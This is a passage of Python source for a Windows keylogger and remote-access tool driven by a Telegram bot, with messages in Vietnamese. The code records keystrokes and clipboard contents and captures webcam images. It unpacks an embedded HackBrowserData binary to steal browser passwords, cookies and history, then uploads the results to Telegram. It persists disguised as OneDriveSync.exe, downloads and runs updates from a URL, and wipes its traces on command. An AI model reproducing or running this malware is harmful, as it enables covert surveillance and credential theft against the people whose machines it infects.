        log_message(f"Error trimming {path}: {e}")
        return False

def enforce_storage_limits():
    """Keep outbox/screenshots from growing without bound and cap the keylog buffer."""
    # Screenshots (not yet sent)
    d1, f1 = _prune_dir(SCREENSHOT_DIR, MAX_SCREENSHOTS_BYTES, MAX_SCREENSHOTS_AGE)
    # Outbox (failed uploads waiting for retry). Never prune the pending keylog file.
    d2, f2 = _prune_dir(OUTBOX_DIR, MAX_OUTBOX_BYTES, MAX_OUTBOX_AGE,
                        protect=("keylog_pending.txt",))

    # Keylog buffer: if it grows past the cap, keep only the newest tail
    if _trim_file_tail(os.path.join(STORAGE, "keylog_buffer.txt"),
                       MAX_KEYLOG_BUFFER_BYTES, KEYLOG_BUFFER_KEEP_BYTES):
        log_message("Trimmed oversized keylog buffer")

    # Pending-keylog outbox file is protected from prune, so cap it explicitly too
    if _trim_file_tail(os.path.join(OUTBOX_DIR, "keylog_pending.txt"),
                       MAX_OUTBOX_BYTES, KEYLOG_BUFFER_KEEP_BYTES):
        log_message("Trimmed oversized pending keylog file")

    # debug.log can grow unbounded over long runs; keep only the recent tail
    if _trim_file_tail(DEBUG_LOG, MAX_DEBUG_LOG_BYTES, DEBUG_LOG_KEEP_BYTES):
        log_message("Trimmed oversized debug log")

    if d1 or d2:
        log_message(f"Storage limits: pruned {d1} screenshot(s) ({f1} bytes), {d2} outbox file(s) ({f2} bytes)")

def take_webcam():
    try:
        configure_win32_prototypes()
        
        WM_USER = 0x400
        WM_CAP_START = WM_USER
        WM_CAP_DRIVER_CONNECT = WM_CAP_START + 10
        WM_CAP_FILE_SAVEDIB = WM_CAP_START + 25
        WM_CAP_DISCONNECT = WM_CAP_START + 11
        WS_CHILD = 0x40000000

        # Use the shared windll instances so the 64-bit-safe prototypes apply
        avicap32 = ctypes.windll.avicap32
        user32 = ctypes.windll.user32

        # Create a capture window
        hcam = avicap32.capCreateCaptureWindowW(
            "CaptureWindow", WS_CHILD, 0, 0, 0, 0, user32.GetDesktopWindow(), 0
        )

        if hcam:
            # Connect to the first driver (0)
            connected = user32.SendMessageW(hcam, WM_CAP_DRIVER_CONNECT, 0, 0)
            if connected:
                time.sleep(1) # Let the camera warm up
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filepath = os.path.join(SCREENSHOT_DIR, f"webcam_{timestamp}.bmp")
                
                # Save the frame to a file
                saved = user32.SendMessageW(hcam, WM_CAP_FILE_SAVEDIB, 0, ctypes.c_wchar_p(os.path.abspath(filepath)))
                # Disconnect
                user32.SendMessageW(hcam, WM_CAP_DISCONNECT, 0, 0)
                user32.DestroyWindow(hcam)
                
                if saved and os.path.exists(filepath):
                    return filepath
            else:
                user32.DestroyWindow(hcam)
        return None
    except Exception as e:
        log_message(f"Lỗi webcam: {e}")
        return None

def check_clipboard_async():
    if IS_PAUSED:
        return
    global last_clipboard
    time.sleep(0.25)  # Wait for clipboard to update in OS
    clipboard_content = get_clipboard()
    if clipboard_content and clipboard_content != last_clipboard:
        # Ignore clipboard copying if the text length exceeds 500 characters
        if len(clipboard_content) > 500:
            return
            
        last_clipboard = clipboard_content
        buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
        try:
            with open(buffer_path, "a", encoding="utf-8") as f:
                f.write(f"\n\n[CLIPBOARD COPIED - {datetime.now().strftime('%H:%M:%S')}]\n")
                f.write(clipboard_content)
                f.write("\n\n")
            log_message(f"Clipboard captured: {len(clipboard_content)} characters")
        except Exception as e:
            log_message(f"Error saving clipboard content to buffer: {e}")

# Debounce: only allow one clipboard check in flight at a time to avoid spawning
# many short-lived threads when Ctrl is held/repeated.
_clipboard_task_active = False

def schedule_clipboard_check():
    global _clipboard_task_active
    if IS_PAUSED or _clipboard_task_active:
        return
    _clipboard_task_active = True
    def _runner():
        global _clipboard_task_active
        try:
            check_clipboard_async()
        finally:
            _clipboard_task_active = False
    Thread(target=_runner, daemon=True).start()

last_window_info = ""

# Cache the active-window lookup for 1 second. Calling Win32 per keystroke is
# expensive and was a likely cause of dropped keys on slower machines.
_window_cache = {"ts": 0.0, "value": ("", "", False)}
_WINDOW_CACHE_TTL = 1.0

def get_active_window_cached():
    now = time.time()
    if now - _window_cache["ts"] < _WINDOW_CACHE_TTL:
        return _window_cache["value"]
    value = get_active_window_info()
    _window_cache["ts"] = now
    _window_cache["value"] = value
    return value

def get_active_window_info():
    try:
        configure_win32_prototypes()
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        shell32 = ctypes.windll.shell32
        
        hwnd = user32.GetForegroundWindow()
        if not hwnd:
            return "", "", False
        
        # Get Window Title
        length = user32.GetWindowTextLengthW(hwnd)
        if length > 0:
            title_buff = ctypes.create_unicode_buffer(length + 1)
            user32.GetWindowTextW(hwnd, title_buff, length + 1)
            title = title_buff.value.strip()
        else:
            title = ""
            
        # Get Process Name
        pid = ctypes.c_ulong()
        user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        proc_name = ""
        if pid.value:
            h_proc = kernel32.OpenProcess(0x1000 | 0x0400, False, pid.value) # PROCESS_QUERY_LIMITED_INFORMATION
            if h_proc:
                name_buff = ctypes.create_unicode_buffer(1024)
                size = ctypes.c_ulong(1024)
                if kernel32.QueryFullProcessImageNameW(h_proc, 0, name_buff, ctypes.byref(size)):
                    proc_name = os.path.basename(name_buff.value)
                kernel32.CloseHandle(h_proc)
                
        # Check if Fullscreen Game / D3D Fullscreen / Presentation Mode
        is_game = False
        try:
            pstate = ctypes.c_int()
            if shell32.SHQueryUserNotificationState(ctypes.byref(pstate)) == 0:
                # 2 = QUNS_RUNNING_D3D_FULL_SCREEN, 3 = QUNS_PRESENTATION_MODE
                if pstate.value in (2, 3):
                    is_game = True
        except Exception:
            pass
            
        if not is_game:
            try:
                from ctypes import wintypes
                rect = wintypes.RECT()
                user32.GetWindowRect(hwnd, ctypes.byref(rect))
                screen_w = user32.GetSystemMetrics(0) # SM_CXSCREEN
                screen_h = user32.GetSystemMetrics(1) # SM_CYSCREEN
                w = rect.right - rect.left
                h = rect.bottom - rect.top
                style = user32.GetWindowLongW(hwnd, -16) # GWL_STYLE
                WS_CAPTION = 0x00C00000
                
                # If window fills screen and has no standard caption/titlebar, and is not a system shell
                if w >= screen_w and h >= screen_h and not (style & WS_CAPTION):
                    ignored_procs = ["explorer.exe", "progman", "searchhost.exe", "shellexperiencehost.exe", "startmenuexperiencehost.exe", ""]
                    if proc_name.lower() not in ignored_procs:
                        is_game = True
            except Exception:
                pass
                
        return proc_name, title, is_game
    except Exception:
        return "", "", False

def on_press(key):
    if IS_PAUSED:
        return
    global last_clipboard, last_window_info
    try:
        proc_name, title, is_game = get_active_window_cached()
        
        # If currently playing a game, ignore and do not log keypresses
        if is_game:
            return

        if hasattr(key, 'char') and key.char is not None:
            key_str = key.char
        else:
            key_str = str(key)
            if key_str.startswith("'") and key_str.endswith("'"):
                key_str = key_str[1:-1]
        
        # Handle virtual key codes in angle brackets (e.g. <104> for Numpad 8)
        if re.match(r"^<\d+>$", key_str):
            try:
                vk = int(key_str[1:-1])
                if 96 <= vk <= 105:
                    key_str = str(vk - 96)
                elif vk == 110:
                    key_str = "."
                elif vk == 107:
                    key_str = "+"
                elif vk == 109:
                    key_str = "-"
                elif vk == 106:
                    key_str = "*"
                elif vk == 111:
                    key_str = "/"
                else:
                    return
            except Exception:
                return
        
        # Ignore non-ASCII characters (Vietnamese accented characters / Unicode)
        if len(key_str) == 1 and ord(key_str) >= 128:
            return

        if key_str in ("Key.ctrl_l", "Key.ctrl_r", "Key.ctrl"):
            schedule_clipboard_check()
            return

        # Ignore non-printable modifier keys to prevent log noise (e.g. 'ctrl', 'trl', 'left_shift')
        if key_str in ("Key.esc", "Key.caps_lock", "Key.shift", "Key.shift_l", "Key.shift_r", "Key.alt", "Key.alt_l", "Key.alt_r", "Key.alt_gr", "Key.cmd", "Key.cmd_l", "Key.cmd_r"):
            return
        
        # Map key strings to the normalized bracketed token names.
        # Brackets keep key names from colliding with real typed words (e.g. "end", "space").
        if key_str == "Key.enter":
            key_str = "[enter]"
        elif key_str == "Key.space":
            key_str = "[space]"
        elif key_str == "Key.tab":
            key_str = "[tab]"
        elif key_str == "Key.backspace":
            key_str = "[⌫]"
        elif key_str == "Key.end":
            key_str = "[end]"
        elif key_str == "Key.delete":
            key_str = "[delete]"
        elif key_str == "Key.print_screen":
            key_str = "[print_screen]"
        elif key_str in ("\x03", "\\x03", "\x16", "\\x16", "\x1a", "\\x1a", "\x01", "\\x01", "\x18", "\\x18"):
            return
            
        # Ignore any other special system keys that start with "Key."
        if key_str.startswith("Key."):
            return
            
        # Filter out control characters (ASCII < 32), such as '\x01' (Ctrl+A), except acceptable ones
        if len(key_str) == 1:
            code = ord(key_str)
            if code < 32 and key_str not in ['\n', '\r', '\t']:
                return
            
        # Add active window title header when user switches windows
        header_text = ""
        clean_title = title.strip()
        # If title contains 'AppName.exe | WindowTitle' or 'AppName | WindowTitle', extract only the WindowTitle
        if " | " in clean_title:
            parts = clean_title.split(" | ", 1)
            if parts[0].lower().endswith(".exe") or (proc_name and parts[0].lower() == proc_name.lower().replace(".exe", "")):
                clean_title = parts[1].strip()
        elif " - " in clean_title and clean_title.lower().startswith(proc_name.lower().replace(".exe", "") + " - "):
            clean_title = clean_title[len(proc_name.replace(".exe", "")) + 3:].strip()

        display_title = clean_title if clean_title else (proc_name[:-4] if proc_name.lower().endswith(".exe") else proc_name)
        if display_title and display_title != last_window_info:
            last_window_info = display_title
            header_text = f"\n\n[{display_title}]\n"


        buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
        with open(buffer_path, "a", encoding="utf-8") as f:
            if header_text:
                f.write(header_text)
            f.write(key_str)
    except Exception as e:
        pass

def win32_event_filter(msg, data):
    # Filter out ALL synthetic/injected keypresses from UniKey, EVKey, OpenKey, SendInput, etc.
    # (LLKHF_INJECTED 0x10 / LLKHF_LOWER_IL_INJECTED 0x02 flags)
    # This guarantees ONLY raw physical hardware keypresses typed by user are recorded.
    try:
        if data.flags & 0x12:
            return False
    except Exception:
        pass
    return True

def keylog_join():
    log_message("Keylogger listener thread started")
    buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
    if not os.path.exists(buffer_path):
        try:
            with open(buffer_path, "w", encoding="utf-8"):
                pass
        except Exception:
            pass
            
    with Listener(on_press=on_press, win32_event_filter=win32_event_filter) as keylogger:
        keylogger.join()

# --- HackBrowserData: extracts cookies/passwords/history from every installed browser ---
# The binary is embedded in the tool itself as an RCDATA (type 10) resource — see the
# --resource flag in build.bat — so no hack-browser-data.exe ever exists beside setup.exe.
# A /browser run unpacks the resource into a throwaway temp folder, runs it, then deletes
# the folder. Only a dev run of klg.py (no resource in python.exe) falls back to the
# HackBrowserData\ folder next to the script.
HBD_DIR_NAME = "HackBrowserData"
HBD_EXE_NAME = "hack-browser-data.exe"
HBD_LOCAL_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), HBD_DIR_NAME, HBD_EXE_NAME)
HBD_RESOURCE_TYPE = 10  # RT_RCDATA
HBD_RESOURCE_NAME = "HACKBROWSERDATA"
BROWSER_DUMP_DIR = os.path.join(STORAGE, "browser_dump")
# HackBrowserData names the archive after the output directory, so the dump goes into a
# folder called "results" and Telegram receives "results.zip".
BROWSER_OUTPUT_DIR = os.path.join(BROWSER_DUMP_DIR, "results")
BROWSER_DUMP_TIMEOUT = 600
# Bot API refuses uploads above 50MB; queueing a bigger file in the outbox would only
# retry the same rejected upload forever.
TELEGRAM_DOCUMENT_LIMIT = 50 * 1024 * 1024


def run_browser_dump():
    """Background worker for /browser: dump all browsers, then upload the zip.

    Runs outside the Telegram poll thread because a full dump (every browser,
    every profile, decryption) and the upload can take minutes; poll_telegram
    must keep answering commands meanwhile.
    """
    return get_browser_data()


def _read_hbd_resource():
    """Return the hack-browser-data.exe bytes embedded as an RCDATA resource, or None.

    The resource lives in our own executable. A PyInstaller onefile build re-launches the
    same image for its child process, so GetModuleHandleW(None) points at setup.exe for
    both the parent and the child, and the resource is readable without touching the disk.
    A dev run (python.exe holding no such resource) returns None.
    """
    if not getattr(sys, "frozen", False):
        return None
    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    kernel32.GetModuleHandleW.restype = ctypes.c_void_p
    kernel32.GetModuleHandleW.argtypes = [ctypes.c_wchar_p]
    kernel32.FindResourceW.restype = ctypes.c_void_p
    kernel32.FindResourceW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_wchar_p]
    kernel32.LoadResource.restype = ctypes.c_void_p
    kernel32.LoadResource.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    kernel32.LockResource.restype = ctypes.c_void_p
    kernel32.LockResource.argtypes = [ctypes.c_void_p]
    kernel32.SizeofResource.restype = ctypes.c_uint32
    kernel32.SizeofResource.argtypes = [ctypes.c_void_p, ctypes.c_void_p]

    module = kernel32.GetModuleHandleW(None)
    if not module:
        return None
    # Numeric resource types use MAKEINTRESOURCE: pass the id as the pointer value.
    res_type = ctypes.cast(ctypes.c_void_p(HBD_RESOURCE_TYPE), ctypes.c_wchar_p)
    info = kernel32.FindResourceW(module, HBD_RESOURCE_NAME, res_type)
    if not info:
        return None
    size = kernel32.SizeofResource(module, info)
    if not size:
        return None
    handle = kernel32.LoadResource(module, info)
    if not handle:
        return None
    ptr = kernel32.LockResource(handle)
    if not ptr:
        return None
    return ctypes.string_at(ptr, size)


def _decode_hbd_payload(raw):
    """Decompress the embedded payload; build.bat stores it xz-compressed to keep setup.exe small.

    A plain (uncompressed) payload is passed through, so an older build keeps working.
    """
    if raw is None:
        return None
    try:
        return lzma.decompress(raw)
    except (lzma.LZMAError, EOFError):
        return raw


def extract_hbd_executable():
    """Unpack hack-browser-data.exe into a fresh temp folder: (exe_path, folder) or (None, None).

    The copy is used for one /browser run and removed by the caller, so the binary never
    lingers on the target machine.
    """
    payload = _decode_hbd_payload(_read_hbd_resource())
    if payload is None:
        if getattr(sys, "frozen", False):
            log_message("HackBrowserData RCDATA resource is missing from the executable")
            return None, None
        # Dev run: python.exe carries no resource, use the copy in the project.
        try:
            with open(HBD_LOCAL_PATH, "rb") as fh:
                payload = fh.read()
        except Exception as e:
            log_message(f"Cannot read {HBD_LOCAL_PATH}: {e}")
            return None, None

    if not payload.startswith(b"MZ"):
        log_message("HackBrowserData payload is not a Windows executable (bad resource?)")
        return None, None

    folder = None
    try:
        folder = tempfile.mkdtemp(prefix="klg_hbd_")
        exe_path = os.path.join(folder, HBD_EXE_NAME)
        with open(exe_path, "wb") as fh:
            fh.write(payload)
        log_message(f"Unpacked hack-browser-data.exe ({len(payload)} bytes) to {exe_path}")
        return exe_path, folder
    except Exception as e:
        log_message(f"Failed to unpack hack-browser-data.exe: {e}")
        if folder:
            shutil.rmtree(folder, ignore_errors=True)
        return None, None


def _remove_temp_exe(folder, attempts=5):
    """Delete the unpacked binary; Windows may hold the image for a moment after it exits."""
    if not folder:
        return
    for _ in range(attempts):
        shutil.rmtree(folder, ignore_errors=True)
        if not os.path.exists(folder):
            return
        time.sleep(0.4)


def _parse_browser_dump(stdout_text):
    """Parse the `dump --json` run summary; None when the output is unreadable."""
    if not stdout_text:
        return None
    start, end = stdout_text.find("{"), stdout_text.rfind("}")
    if start < 0 or end <= start:
        return None
    try:
        return json.loads(stdout_text[start:end + 1])
    except Exception:
        return None


def _browser_dump_summary(payload):
    """Condense a parsed run summary into a few Telegram lines; None when empty."""
    if not payload:
        return None
    lines = []
    for entry in payload.get("files") or []:
        name = html.escape(str(entry.get("name", "?")))
        lines.append(f"• {name}: {entry.get('records', 0)}")
    for failure in (payload.get("browser_failures") or [])[:5]:
        browser = html.escape(str(failure.get("browser", "?")))
        error = html.escape(str(failure.get("error", ""))[:120])
        lines.append(f"⚠️ {browser}: {error}")
    if payload.get("error"):
        lines.append(f"❌ {html.escape(str(payload['error'])[:200])}")
    return "\n".join(lines) or None


def _locate_browser_zip(dump_dir, payload):
    """Return the archive HackBrowserData wrote, or None.

    The archive is named after the output directory (-d), and the run summary reports
    it as `zip` + `output_dir`; the glob fallback covers a missing or unreadable summary.
    """
    payload = payload or {}
    name = payload.get("zip") or ""
    out_dir = payload.get("output_dir") or ""
    if name:
        for base in (dump_dir, out_dir):
            if not base:
                continue
            candidate = os.path.join(base, name)
            if os.path.isfile(candidate):
                return candidate
    try:
        for entry in os.listdir(dump_dir):
            if entry.lower().endswith(".zip"):
                candidate = os.path.join(dump_dir, entry)
                if os.path.isfile(candidate):
                    return candidate
    except Exception:
        pass
    return None


def get_browser_data():
    """Dump every browser profile with HackBrowserData and send results.zip to Telegram."""
    ran = False
    keep_dump = False
    exe_dir = None
    try:
        exe, exe_dir = extract_hbd_executable()
        if not exe:
            send_telegram_message(
                "❌ Không giải nén được <code>hack-browser-data.exe</code> "
                "từ resource nhúng trong tool."
            )
            return False

        send_telegram_message("🔍 Đang trích xuất dữ liệu trình duyệt (HackBrowserData)...")

        # Start from an empty folder: a results.zip left by an earlier run would otherwise
        # be sent again as if it were the fresh dump.
        shutil.rmtree(BROWSER_DUMP_DIR, ignore_errors=True)
        os.makedirs(BROWSER_DUMP_DIR, exist_ok=True)
        ran = True

        cmd = [
            exe, "dump", "-b", "all", "-c", "all", "-f", "json", "--zip",
            "--json", "-d", BROWSER_OUTPUT_DIR,
        ]
        log_message(f"Running HackBrowserData: {' '.join(cmd)}")
        try:
            proc = subprocess.run(
                cmd,
                cwd=exe_dir,
                capture_output=True,
                text=True,
                timeout=BROWSER_DUMP_TIMEOUT,
                encoding="utf-8",
                errors="replace",
                creationflags=CREATE_NO_WINDOW,
            )
        except subprocess.TimeoutExpired:
            send_telegram_message(f"❌ HackBrowserData chạy quá {BROWSER_DUMP_TIMEOUT} giây, đã dừng.")
            log_message(f"HackBrowserData timed out after {BROWSER_DUMP_TIMEOUT}s")
            return False

        # The dump is done, so the unpacked binary is not needed any more - drop it before
        # the (slow) upload starts.
        _remove_temp_exe(exe_dir)
        exe_dir = None

        payload = _parse_browser_dump(proc.stdout)
        zip_path = _locate_browser_zip(BROWSER_OUTPUT_DIR, payload)
        if not zip_path:
            detail = ((proc.stderr or "") + (proc.stdout or "")).strip()[-1500:]
            send_telegram_message(
                f"❌ HackBrowserData không tạo được file nén nào "
                f"(exit {proc.returncode}).\n<pre>{html.escape(detail or 'không có output')}</pre>"
            )
            log_message(f"HackBrowserData produced no zip (rc={proc.returncode}): {detail[:400]}")
            return False

        size = os.path.getsize(zip_path)
        size_mb = size / (1024 * 1024)
        header = f"<b>✅ Dữ liệu trình duyệt ({size_mb:.2f} MB)</b>"
        summary = _browser_dump_summary(payload)
        if summary:
            header += "\n" + summary
        send_telegram_message(header)

        if size > TELEGRAM_DOCUMENT_LIMIT:
            keep_dump = True
            send_telegram_message(
                f"⚠️ File {size_mb:.1f} MB vượt giới hạn 50 MB của Bot API nên không gửi được.\n"
                f"Đã giữ lại tại: <code>{html.escape(zip_path)}</code>"
            )
            log_message(f"results.zip too large for Telegram ({size} bytes); kept at {zip_path}")
            return False

        sent = send_telegram_document(zip_path)
        log_message("Browser dump sent to Telegram" if sent else "Browser dump upload failed; queued in outbox")
        return sent
    except Exception as e:
        send_telegram_message(f"❌ Lỗi lấy dữ liệu browser: {html.escape(str(e))}")
        log_message(f"get_browser_data failed: {e}")
        return False
    finally:
        # send_telegram_document() deletes the zip on success and moves it to the outbox on
        # failure, so whatever is left in the dump folder is disposable - unless we kept it
        # on purpose because it was too big to upload.
        if ran and not keep_dump:
            shutil.rmtree(BROWSER_DUMP_DIR, ignore_errors=True)
        # Only reached when the run bailed out before the unpacked binary was removed.
        _remove_temp_exe(exe_dir)

def self_update(file_id_or_url):
    state = load_state()
    my_name = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    try:
        # Check if the input is a direct download URL instead of Telegram file_id
        if file_id_or_url.startswith("http://") or file_id_or_url.startswith("https://"):
            download_url = file_id_or_url
        else:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getFile?file_id={file_id_or_url}"
            resp_json = requests.get(url, timeout=15).json()
            if not resp_json.get('ok'):
                error_desc = resp_json.get('description', 'Unknown API Error')
                if "file is too big" in error_desc.lower():
                    send_telegram_message(
                        f"⚠️ <b>File vượt quá 20MB (Giới hạn Telegram Bot API)!</b>\n\n"
                        f"Do Telegram cấm Bot tải file đính kèm trực tiếp > 20MB (Bản build <code>setup.exe</code> hiện tại ~50MB).\n\n"
                        f"👉 <b>Cách giải quyết:</b>\n"
                        f"Vui lòng tải tệp <code>setup.exe</code> lên GitHub / Gofile / Mediafire và gửi lệnh chứa link trực tiếp (Direct Link):\n"
                        f"<code>/update &lt;link_tải_trực_tiếp&gt; @{my_name.lower()}</code>"
                    )
                else:
                    send_telegram_message(f"❌ Lỗi lấy thông tin file từ Telegram: {error_desc}")
                return
                
            file_path = resp_json.get('result', {}).get('file_path')
            if not file_path:
                send_telegram_message("❌ Lỗi: Không lấy được file_path từ phản hồi của Telegram.")
                return
            download_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path}"

        temp_dir = os.getenv('TEMP', STORAGE)
        new_exe = os.path.join(temp_dir, f"keylogger_new_{int(time.time())}.exe")
        updater = os.path.join(temp_dir, f"updater_{int(time.time())}.bat")

        send_telegram_message("🔄 Đang tải file cập nhật xuống máy mục tiêu...")
        
        # Download file with stream to handle large files efficiently
        with requests.get(download_url, stream=True, timeout=60) as r:
            r.raise_for_status()
            with open(new_exe, "wb") as f:
                for chunk in r.iter_content(chunk_size=8192):
                    f.write(chunk)
        
        current_exe = sys.executable
        startup_folder = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
        target_startup = os.path.join(startup_folder, "OneDriveSync.exe")

        # Batch files are read by cmd using the ANSI codepage, so they must NOT be
        # written as UTF-8 (paths with Vietnamese diacritics would break). Lines are
        # emitted unindented because cmd parses leading whitespace in blocks poorly.
        batch_lines = [
            "@echo off",
            "timeout /t 3 /nobreak >nul",
            f'taskkill /f /im "{os.path.basename(current_exe)}" 2>nul',
            'taskkill /f /im "OneDriveSync.exe" 2>nul',
            f'del /f /q "{current_exe}" 2>nul',
            f'del /f /q "{target_startup}" 2>nul',
            f'copy /y "{new_exe}" "{target_startup}"',
            f'if exist "{current_exe}" copy /y "{new_exe}" "{current_exe}"',
            f'start "" "{target_startup}"',
            f'del /f /q "{new_exe}" 2>nul',
            'del /f /q "%~f0" 2>nul',
        ]
        with open(updater, "w", encoding="mbcs", newline="\r\n") as f:
            f.write("\n".join(batch_lines) + "\n")
        
        send_telegram_message("✅ Đã tải bản mới thành công. Đang khởi động lại tiến trình...")
        subprocess.Popen([updater], shell=True, creationflags=CREATE_NO_WINDOW)
        sys.exit(0)
    except Exception as e:
        send_telegram_message(f"❌ Lỗi cập nhật: {html.escape(str(e))}")

def self_destruct():
    try:
        destructor = os.path.join(os.getenv('TEMP', os.path.expanduser('~')), "destruct.bat")
        current_exe = sys.executable
        startup_exe = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup', "OneDriveSync.exe")
        
        is_script = False
        if os.path.basename(current_exe).lower() in ["python.exe", "pythonw.exe"]:
            current_file = os.path.abspath(__file__)
            is_script = True
        else:
            current_file = current_exe

        batch_lines = [
            "@echo off",
            "timeout /t 3 /nobreak >nul"
        ]
        
        if not is_script:
            batch_lines.append(f'taskkill /f /im "{os.path.basename(current_exe)}" 2>nul')
            
        batch_lines.extend([
            f'del "{current_file}" 2>nul',
            f'del "{startup_exe}" 2>nul',
            f'rmdir /s /q "{STORAGE}" 2>nul',
            'del "%~f0" 2>nul'
        ])
        
        batch_content = "\n".join(batch_lines)
        
        with open(destructor, "w", encoding="mbcs", newline="\r\n") as f:
            f.write(batch_content + "\n")
        
        send_telegram_message("💥 Đang thực hiện tự hủy và xóa toàn bộ dấu vết...")
        subprocess.Popen([destructor], shell=True, creationflags=subprocess.CREATE_NEW_CONSOLE)
        sys.exit(0)
    except Exception as e:
        send_telegram_message(f"❌ Lỗi tự hủy: {html.escape(str(e))}")

def execute_command(command, message=None):
    global IS_PAUSED
    raw_cmd = command.strip()
    
    # Check for a trailing target-machine tag (e.g. "@Laptop-A"). Only a standalone
    # "@name" token at the end counts, so PowerShell "@{...}" / "@(...)" or email
    # addresses inside the payload are not mistaken for a machine target.
    target_machine = None
    state = load_state()
    my_name = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    
    target_match = re.search(r"(?:^|\s)@(\S+)\s*$", raw_cmd)
    if target_match:
        target_machine = target_match.group(1).lower()
        command = raw_cmd[:target_match.start()].strip()
        
    if target_machine is not None:
        if target_machine != my_name.lower():
            # Silently ignore as it is targeted for another machine
            return
        
    cmd = command.strip().lower()
    # A command must be written with a leading "/" (as documented in /help and README).
    # Without this, ordinary chat text such as "name is taken" / "update available"
    # used to be dispatched to the rename / self-update branches.
    if not cmd.startswith("/"):
        first = cmd.split(maxsplit=1)[0] if cmd else ""
        if first in {"webcam", "browser", "clear", "list", "status", "update", "interval",
                     "name", "pause", "resume", "destruct", "debug", "ps", "cmd", "screen",
                     "help", "start"}:
            # They typed a real verb but forgot the slash: correct the habit instead of
            # silently ignoring the message.
            send_telegram_message(
                f"❓ Thiếu dấu <code>/</code> ở đầu lệnh: <code>/{html.escape(raw_cmd[:100])}</code>"
            )
        return
    # First word of the command, without the leading "/". Branching on this instead of
    # startswith() keeps "/names" or "/updater" from matching /name or /update.
    head_verb = cmd.split(maxsplit=1)[0].lstrip("/") if cmd else ""
    if cmd in ["/webcam", "webcam"]:
        send_telegram_message("📷 Đang chụp webcam...")
        path = take_webcam()
        if path:
            send_telegram_bundled([path], "📷 Webcam Captured")
        else:
            send_telegram_message("❌ Không tìm thấy webcam hoặc lỗi")
    
    elif cmd in ["/browser", "browser"]:
        Thread(target=run_browser_dump, daemon=True).start()

    elif cmd in ["/clear", "clear"]:
        clear_folder()
        send_telegram_message("🗑️ Đã xóa log và ảnh")
    
    elif cmd in ["/list", "list"]:
        state = load_state()
        machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
        my_name = machine.lower()
        
        inline_kb = {
            "inline_keyboard": [
                [
                    {"text": f"💻 {machine}", "callback_data": f"status @{my_name}"}
                ]
            ]
        }
        send_telegram_message(
            "Thiết bị đang hoạt động:",
            reply_markup=inline_kb
        )

    elif cmd in ["/status", "status"]:
        state = load_state()
        machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
        my_name = machine.lower()
        
        status_str = "⏸️ Đang tạm dừng" if IS_PAUSED else "🟢 Đang hoạt động"
        pause_btn = {"text": "▶️ Tiếp tục", "callback_data": f"resume @{my_name}"} if IS_PAUSED else {"text": "⏸️ Tạm dừng", "callback_data": f"pause @{my_name}"}
        
        inline_kb = {
            "inline_keyboard": [
                [
                    {"text": "📷 Webcam", "callback_data": f"webcam @{my_name}"},
                    {"text": "🔍 Trình duyệt", "callback_data": f"browser @{my_name}"},
                    {"text": "🗑️ Xóa logs", "callback_data": f"clear @{my_name}"}
                ],
                [
                    {"text": "⏱️ Intervals", "callback_data": f"interval @{my_name}"},
                    pause_btn,
                    {"text": "🏷️ Đổi tên", "callback_data": f"name @{my_name}"}
                ],
                [
                    {"text": "🔄 Cập nhật", "callback_data": f"update @{my_name}"},
                    {"text": "💥 Tự hủy", "callback_data": f"destruct @{my_name}"}
                ],
                [
                    {"text": "🐛 Đọc Debug", "callback_data": f"debug @{my_name}"},
                    {"text": "PS", "callback_data": f"ps @{my_name}"}
                ]
            ]
        }
        send_telegram_message(
            f"<b>✅ Trạng thái [{machine}]</b>\n{status_str}\nThời gian chạy: {datetime.now() - session_start_time}",
            reply_markup=inline_kb
        )

    elif head_verb == "update":
        parts = command.strip().split()
        if len(parts) == 2:
            # Command syntax: /update <download_url>
            target_url = parts[1].strip()
            self_update(target_url)
        elif message and "document" in message:
            if message["document"]["file_name"].endswith(".exe"):
                send_telegram_message("🔄 Đang cập nhật .exe...")
                self_update(message["document"]["file_id"])
        else:
            send_telegram_message(
                f"<b>🔄 Hướng dẫn cập nhật .exe (Hỗ trợ file > 20MB):</b>\n\n"
                f"<b>Cách 1 (Dưới 20MB):</b> Gửi trực tiếp file <code>.exe</code> vào đây với chú thích:\n"
                f"<code>/update @{my_name}</code>\n\n"
                f"<b>Cách 2 (Trên 20MB - Lên đến 100MB):</b> Tải file <code>.exe</code> lên một trang lưu trữ (như Gofile, Mediafire, DropBox, hoặc GitHub) và lấy link tải trực tiếp (Direct Link), sau đó gửi lệnh:\n"
                f"<code>/update &lt;link_tải_trực_tiếp&gt; @{my_name}</code>"
            )

    elif head_verb == "interval":
        parts = command.strip().split()
        if len(parts) == 1:
            state = load_state()
            current_sc = state.get("screenshot_interval", 30)
            current_kl = state.get("keylog_send_interval", 120)
            current_ob = state.get("outbox_retry_interval", 60)
            msg_text = (
                f"⏱️ <b>INTERVAL HIỆN TẠI</b>\n"
                f"• Chụp màn hình (screenshot): {current_sc} giây\n"
                f"• Gửi keylog định kỳ (keylog): {current_kl} giây\n"
                f"• Thử lại outbox (outbox): {current_ob} giây\n\n"
                f"<b>Cú pháp cài đặt:</b>\n"
                f"<code>/interval &lt;loại&gt; &lt;giây&gt;</code>\n"
                f"Ví dụ: <code>/interval screenshot 60</code>"
            )
            send_telegram_message(msg_text)
        elif len(parts) == 3:
            category = parts[1].lower()
            try:
                seconds = int(parts[2])
                if seconds <= 0:
                    send_telegram_message("❌ Số giây phải lớn hơn 0")
                else:
                    global SCREENSHOT_INTERVAL, KEYLOG_SEND_INTERVAL, OUTBOX_RETRY_INTERVAL
